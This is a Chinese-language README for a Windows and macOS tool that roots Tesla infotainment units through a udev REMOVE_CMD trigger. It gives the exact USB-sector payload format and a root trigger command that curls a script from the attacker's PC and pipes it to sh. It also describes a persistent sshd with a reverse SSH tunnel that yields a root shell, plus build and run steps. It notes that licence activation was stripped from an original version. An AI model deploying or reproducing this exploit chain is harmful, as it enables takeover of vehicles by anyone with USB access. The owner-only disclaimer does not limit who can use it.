<div align="center">

# Tesla Root SSH

**特斯拉车机一键 Root + SSH 通道 —— Windows / macOS 双平台**

利用车机 udev 的 `REMOVE_CMD` 触发链：特制 U 盘 → 拔盘触发 → 车机从本机 `HTTP:8000` 下载并执行脚本 → 建立反向 SSH 隧道 → 本机拿到 root shell。

Windows 版（C# / .NET 10 WinForms）与 macOS 版（SwiftUI）功能与中文文案 1:1 对应，**卡密 / 联网激活已完全移除**。

</div>

---

## 目录

- [它做什么](#它做什么)
- [原理](#原理)
- [双平台对照](#双平台对照)
- [仓库结构](#仓库结构)
- [快速开始](#快速开始)
- [五个页面](#五个页面)
- [从源码构建](#从源码构建)
- [实现细节与已知坑](#实现细节与已知坑)
- [常见问题](#常见问题)
- [免责声明](#免责声明)

---

## 它做什么

车机固件里有一段 udev 规则，会读取 U 盘末尾扇区的内容，把其中的 `E:xxx=yyy` 解析成环境变量，并在拔盘时以 root 执行 `REMOVE_CMD`。本项目就是这条链路的完整实现：

1. 往 U 盘**末尾第 N-2 扇区**写 512 字节（不动其他数据，U 盘里的文件照常保留）
2. U 盘插到车机 USB 口，等 3~5 秒拔出
3. 车机以 root 执行 `curl http://<PC_IP>:8000/fixip.sh | sh`
4. `fixip.sh` 装好一个独立 sshd（:2222）和一个 `revwatch.sh` 守护进程
5. `revwatch.sh` 用 `ssh -R` 把车机 `127.0.0.1:2222` 反向映射到电脑的 `127.0.0.1:2200`
6. 电脑 `ssh -i id_tesla -p 2200 root@127.0.0.1` → 车机 root shell

隧道建立后，图形界面提供**配置开关表**（读车机 `ldvs` 配置、改值、回读校验）、**自定义命令**、**文件管理**（浏览 / 编辑 / 上传 / 下载，保存前自动 `.bak`）、**AI 帮改**（用你自己的 OpenAI 兼容中转，让 AI 从内置候选里挑要改的项）。

---

## 原理

```
        PC (Windows / macOS)                        Tesla 车机 (Linux)
 ─────────────────────────────                 ──────────────────────────────
  agent_server.py   :8000   ────── HTTP ──────▶  curl 拉 fixip.sh / a.sh
                                                 fixip.sh: 装 sshd:2222 + revwatch

  rev_ssh_server.py :2222   ◀── 反向 SSH ──────  revwatch: ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@PC
                                                 (车机用自己的 sshd 监听 2222)

  PC 127.0.0.1:2200 ──隧道──▶ 车机 127.0.0.1:2222  =  root shell
```

- **车机 → PC:2222**：用户固定为 `rev`，用 `id_rev` 私钥认证；服务端只放行转发到 `127.0.0.1/localhost/::1` 的 `{2200, 2201}` 端口
- **PC → `root@127.0.0.1:2200`**：用 `id_tesla` 私钥，得到车机 root shell
- **U 盘载荷格式**：`"Intel Raid ISM Cfg Sig. "` + `\nE:REMOVE_CMD=<命令>\n`，补零到 512 字节；写入 LBA = `总扇区数 - 2`
- **触发命令**：`/bin/sh -c 'for H in <PC_IP>; do curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'`

`/home` 分区重启后保留，所以**落地过一次之后，后续重连不再需要写盘** —— 直接点「只启动 SSH 通道」即可。

---

## 双平台对照

| 方面 | Windows 版 | macOS 版 |
|---|---|---|
| 界面 | C# / .NET 10 WinForms | SwiftUI（单文件 `main.swift`） |
| 后端 | 内嵌 Windows Python 3.13（`scripts/runtime/`）+ asyncssh | 系统 `/usr/bin/python3` + `_vendor/asyncssh` |
| 造盘 | `\\.\PhysicalDriveN` + WMI 枚举 | `/dev/rdiskN` + `diskutil` |
| 提权 | `app.manifest` asInvoker，写盘时提示右键「以管理员身份运行」（UAC） | `sudo` 运行写盘命令 |
| 防火墙 | `netsh advfirewall` | 首次监听系统弹窗「允许来电连接」 |
| 业务脚本 | `agent_server.py` / `rev_ssh_server.py` / `fixip.template.sh` / `a.sh` / 密钥 —— **与原版逐字节一致** | 同上，同一份文件 |
| 卡密验证 | 原版 `trs-activate.pages.dev` + 绑机 —— **已移除** | 同，已移除 |
| 启动页调试 | 环境变量 `TRS_PAGE=1..5` | 环境变量 `ROOTSSH_PAGE=home/config/cmd/files/ai` |
| 崩溃日志 | `%APPDATA%\TeslaRootSSH\crash.log` | `~/Library/Application Support/TeslaRootSSH/` |

`car_config.py` 是唯一有平台差异的业务脚本：Windows 分支把备份写到 `%APPDATA%\TeslaRootSSH\backups` 并强制 stdout 为 UTF-8（见[已知坑](#实现细节与已知坑)）。

---

## 仓库结构

```
tesla-rootssh/
├── win/                      Windows 版（.NET 10 WinForms）
│   ├── *.cs                  界面 + 业务（Page*.cs 对应五个页签）
│   ├── TeslaRootSSH.csproj
│   ├── app.manifest
│   ├── catalog.tsv           车机配置项候选表（320 项）
│   └── scripts/              Python 后端（内嵌 runtime/ 不进仓库）
│       ├── agent_server.py   HTTP :8000
│       ├── rev_ssh_server.py 反向 SSH :2222
│       ├── car_config.py     配置读写 / dump / export
│       ├── fixip.template.sh 车机脚本模板
│       ├── a.sh              车机常驻 agent（可选）
│       └── ssh/              密钥对
├── mac/                      macOS 版（SwiftUI）
│   ├── app/RootSSH/main.swift
│   ├── app/RootSSH/Info.plist
│   ├── build.sh              一键编译 + 打包 + ad-hoc 签名
│   ├── run.sh                启动 / 停止 8000 + 2222
│   ├── make_usb.py           造盘（写盘 / 生成镜像 / 检查 / 恢复）
│   ├── usbdisk.py            纯 Python 造 MBR + FAT32 镜像
│   ├── netinfo.py            探测本机私有 IP / MAC
│   ├── make_fixip.py         用本机 IP 填 fixip.template.sh
│   ├── connect.sh            连车机 root shell
│   └── ssh/
├── docs/
│   └── 安卓移植可行性.md       Android 端移植可行性调研（含 libaums / MINA SSHD 源码核对）
└── assets/
```

---

## 快速开始

### Windows

1. 下载 Release 里的 `TeslaRootSSH-win-x64.zip`，解压到任意目录（**不要只拷 exe，要整个目录**，`scripts/` 必须一起在）
2. 右键 `TeslaRootSSH.exe` →「以管理员身份运行」（写 U 盘需要）
3. ①页选好网卡（显示 PC 的 IP / MAC）→ 选好 U 盘 → 点「一键制作 U 盘并启动 SSH」
4. 把 U 盘插到车机 USB 口，等 3~5 秒拔出
5. 状态栏出现「车机隧道 2200：已连通」后，点「进入 Root SSH」

### macOS

```sh
# 1) 启动服务（会先生成 fixip.sh，再起 8000 / 2222）
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./run.sh

# 2) 制作并写入 U 盘（会清空该盘！先 diskutil list 确认）
#    多网卡时建议用 --ips 只指定「车机同网段的那台 PC 的 IP」
sudo .venv/bin/python make_usb.py --device /dev/rdiskN --yes --ips "192.168.x.y"

# 3) U 盘插车机 USB 口，等 3~5 秒拔出，隧道自动建立

# 4) 连接 root shell
./connect.sh

# 停止
./run.sh stop
```

也可以直接下载 Release 里的 `Tesla-Root-SSH.dmg`，拖进「应用程序」后打开（已 ad-hoc 签名，首次打开需在「系统设置 → 隐私与安全性」点「仍要打开」）。

只生成镜像不写盘，先看效果：

```sh
.venv/bin/python make_usb.py --image tesla_trigger.img --size-mb 64
.venv/bin/python make_usb.py --hex          # 只看 512 字节载荷扇区
```

---

## 五个页面

| 页签 | 作用 |
|---|---|
| **① U 盘 / SSH 通道** | 选网卡（读 IP / MAC）、选 U 盘（显示目标 LBA）、一键制作、只启动 SSH、进入 Root SSH、扇区检查、恢复 U 盘原扇区、实时状态与日志 |
| **② 车机配置开关** | 隧道连通时用 `car_config.py --dump` 读车机真实当前值，否则回落到 `catalog.tsv`；勾选改值后写入并**回读校验**，支持「还原初始」「导出 CSV」 |
| **③ 自定义命令** | 单行 Linux 命令通过 SSH 在车机执行，输出/报错实时显示，支持历史（↑↓）、停止、清屏 |
| **④ 文件管理** | `ls -la` 浏览、编辑保存（自动生成 `.bak`）、还原 `.bak`、上传 / 下载（scp 走 :2200） |
| **⑤ AI 帮改** | 填你自己的 OpenAI 兼容中转地址 / Key / 模型；AI **只从内置候选里选**可改项，写入仍走车机 `sdv` 并回读校验 |

`catalog.tsv` 格式：`键名 \t 类型 \t 模块 \t 中文说明 \t 默认值 \t ...`（320 项，可自行扩充）。

---

## 从源码构建

### Windows

需要 .NET SDK 10（或在 macOS / Linux 上交叉编译需加 `-p:EnableWindowsTargeting=true`）。

```powershell
dotnet publish -c Release -r win-x64 -p:EnableWindowsTargeting=true
# 产物：bin\Release\net10.0-windows\win-x64\publish\
```

`scripts/runtime/`（内嵌 Python 3.13 + asyncssh）不进版本库，需自行准备：把便携版 Python 放进 `scripts/runtime/`，保证 `runtime/python.exe` 存在。没有内嵌 runtime 时会回落到系统 `python`。

### macOS

需要 Xcode Command Line Tools（`swiftc` + `xcrun`）。

```sh
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./build.sh          # 编译 SwiftUI → 拷脚本 → 装 _vendor → Info.plist + 图标 → ad-hoc 签名
open app/RootSSH.app
```

`build.sh` 里的 `-target arm64-apple-macosx26.0` 按需改成本机架构与部署版本。

---

## 实现细节与已知坑

**U 盘写入位置是 `总扇区数 - 2`，不是最后一个扇区。** Windows 版 `UsbDisk.PayloadOffset()` 按 `(设备长度 / 512 - 2) * 512` 算偏移，再对齐到真实扇区边界；macOS 版 `usbdisk.py` 同理。写错位置车机读不到，且**不会报错**。注意界面显示的 LBA 取自 `IOCTL_DISK_GET_LENGTH_INFO`，不是 WMI 的 `Win32_DiskDrive.Size` —— 后者在虚标容量的 U 盘上会和真实值差出几 MB。

**`catalog.tsv` 必须显式按 UTF-8 读。** Windows 上 Python 子进程 stdout 默认是 ANSI(CP936)，中文会变成 `????`。修法：`car_config.py` 开头 `os.name == "nt"` 时对 `sys.stdout/stderr` 调 `reconfigure(encoding="utf-8")`，`Backend.RunPython` 同时设 `PYTHONUTF8=1` / `PYTHONIOENCODING=utf-8`，读文件用 `Encoding.UTF8`。

**部署必须整体复制目录。** 只拷 `exe + dll` 会因缺 `System.Security.Principal.Windows.dll` 抛 `FileNotFoundException` 后静默退出。用 `xcopy publish C:\TeslaRootSSH\ /E /I /Y /Q`。

**反向 SSH 的端口转发必须显式放行。** asyncssh 的 `SSHServer.server_requested()` 决定是否接受 `ssh -R`；不实现则车机 `ssh -R` 静默失败、`revwatch` 无限重试。本项目的放行条件是 `listen_host ∈ {127.0.0.1, localhost, ::1}` 且 `listen_port ∈ {2200, 2201}`。

**4K 逻辑扇区盘已处理（双平台）。** Windows 版 `UsbDisk.Write()` 先查 `IOCTL_DISK_GET_DRIVE_GEOMETRY_EX` 拿真实逻辑扇区大小；macOS 版 `usbdisk.disk_info()` 从 `diskutil info -plist` 取 `DeviceBlockSize`。两者都「读整块 → 改尾部 512 字节 → 写整块」，4Kn 盘也能写。Windows 写入用 `FILE_FLAG_WRITE_THROUGH`，两平台校验时都**关闭句柄重新打开再读**，绕开写缓存。失败信息带 Win32 错误码的中文说明（写保护 / 4Kn 参数错误 / 设备被占用 / 容量虚标）或首个不一致字节位置，不再统一报成「回读校验失败」。

**macOS 提权写盘走 AppleScript，引号必须用双引号。** `main.swift` 里 `do shell script <script> with administrator privileges` 的脚本串要用 `Backend.osaq()`（AppleScript 双引号字面量，转义 `\` 与 `"`），不能用 `Backend.q()`（shell 单引号）。后者在 AppleScript 里不是字符串定界符，会报 `syntax error: ... 却找到未知的记号 (-2741)`，界面上就显示成「❌ 制作失败」。

**多网卡时建议精确指定 IP。** 自动探测会把 VPN / Parallels / 各类虚拟网卡的私有 IP 都写进触发命令，车机会逐个 `curl`（每个 3 秒超时）。用 `--ips`（mac）或直接在 ①页选网卡（Windows）只写「车机同网段那台 PC 的 IP」，既快又稳。

---

## 常见问题

**Q：状态一直显示「车机隧道 2200：未连接」？**
检查电脑和车机是否在同一可互通的 Wi-Fi；车机侧 `cat /home/tesla/revwatch.log` 看它试了哪些 IP；确认防火墙放行了 8000 / 2222。

**Q：换了 Wi-Fi 之后就不通了？**
需要重新制作 U 盘 —— 触发命令里写死了当时的 PC IP。落地过一次后也可以用「只启动 SSH 通道」+ 车机侧手动 `sh /home/tesla/fixip.sh`（新 IP 会被 `netinfo` 重新填进 `fixip.sh`）。

**Q：U 盘里的文件会不会被清空？**
不会。只写末尾 N-2 那一个 512 字节扇区。「恢复 U 盘原扇区」可以还原（会先备份到 `.bak`）。

**Q：②页的配置读出来是空的？**
隧道未连通时回落到内置 `catalog.tsv`（320 项，只有默认值没有当前值）。连通后走 `car_config.py --dump` 读车机真实值。

**Q：AI 页会不会把我的车机数据传出去？**
不会。API 地址 / Key / 模型只保存在本机，不打包进程序。发给模型的是候选键名与说明，写入始终由本地 `sdv` 执行并回读校验。

---

## 免责声明

本项目仅供**你自己拥有或获授权**车辆的安全研究与自用调试。

- 物理前提：能接触到车机 USB 口
- 适用前提：车机固件支持 udev `REMOVE_CMD` 触发链，且其 `libblkid` 会把 U 盘上的 `E:xxx` 导出成环境变量（不同固件版本需实测）
- 改动车机配置有风险，可能导致功能异常或 OTA 失败。**请先记下原始值，改完确认再离开**；程序在写入前会自动备份
- 研究结束请清理：车机上的 `/home/tesla/fixip.sh`、`revwatch.sh`、`.ssh/sshd_tesla.conf` 及开机自启；电脑上点「停止后台服务」或 `./run.sh stop`

因使用本项目产生的一切后果由使用者自行承担。
